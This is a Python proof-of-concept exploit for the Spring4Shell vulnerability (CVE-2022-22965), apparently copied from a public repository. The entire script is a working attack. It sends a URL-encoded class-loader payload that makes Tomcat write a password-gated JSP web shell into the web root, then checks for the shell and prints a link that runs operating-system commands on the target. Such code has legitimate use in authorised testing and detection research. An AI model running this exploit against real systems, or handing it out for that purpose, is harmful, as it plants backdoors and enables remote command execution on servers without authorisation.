#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# Spring4Shell CVE-2022-22965 POC (from BobTheShoplifter/Spring4Shell-POC)

"""Spring4Shell (CVE-2022-22965) Proof of Concept."""

import argparse
import sys
import time
import urllib3
from urllib.parse import urljoin, urlparse

import requests

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def exploit(url: str) -> None:
    headers = {
        "suffix": "%>//",
        "c1": "Runtime",
        "c2": "<%",
        "DNT": "1",
        "Content-Type": "application/x-www-form-urlencoded",
    }
    data = (
        "class.module.classLoader.resources.context.parent.pipeline.first."
        "pattern=%25%7Bc2%7Di%20if(%22j%22.equals(request.getParameter(%22pwd%22)))"
        "%7B%20java.io.InputStream%20in%20%3D%20%25%7Bc1%7Di.getRuntime().exec"
        "(request.getParameter(%22cmd%22)).getInputStream()%3B%20int%20a%20%3D"
        "%20-1%3B%20byte%5B%5D%20b%20%3D%20new%20byte%5B2048%5D%3B%20while"
        "((a%3Din.read(b))!%3D-1)%7B%20out.println(new%20String(b))%3B%20%7D"
        "%20%7D%20%25%7Bsuffix%7Di"
        "&class.module.classLoader.resources.context.parent.pipeline.first"
        ".suffix=.jsp"
        "&class.module.classLoader.resources.context.parent.pipeline.first"
        ".directory=webapps/ROOT"
        "&class.module.classLoader.resources.context.parent.pipeline.first"
        ".prefix=tomcatwar"
        "&class.module.classLoader.resources.context.parent.pipeline.first"
        ".fileDateFormat="
    )
    try:
        requests.post(url, headers=headers, data=data, timeout=15, allow_redirects=False, verify=False)
        time.sleep(10)
        parsed = urlparse(url)
        rooturl = f"{parsed.scheme}://{parsed.netloc}"
        # Exploit writes to webapps/ROOT, so shell is at root: /tomcatwar.jsp
        shellurl = rooturl.rstrip("/") + "/tomcatwar.jsp"
        r = requests.get(shellurl, timeout=15, allow_redirects=False, stream=True, verify=False)
        if r.status_code == 200:
            print(f"[+] Vulnerable! Webshell: {shellurl}?pwd=j&cmd=whoami")
        else:
            print(f"[-] Not vulnerable: {url}")
    except Exception as e:
        print(f"[-] Error: {e}")


def main() -> None:
    parser = argparse.ArgumentParser(description="Spring4Shell CVE-2022-22965 PoC")
    parser.add_argument("--url", help="Target URL (e.g. http://localhost:8080/mall-admin/greeting)")
    args = parser.parse_args()
    if args.url:
        exploit(args.url)
    else:
        parser.print_help()
        sys.exit(1)


if __name__ == "__main__":
    main()
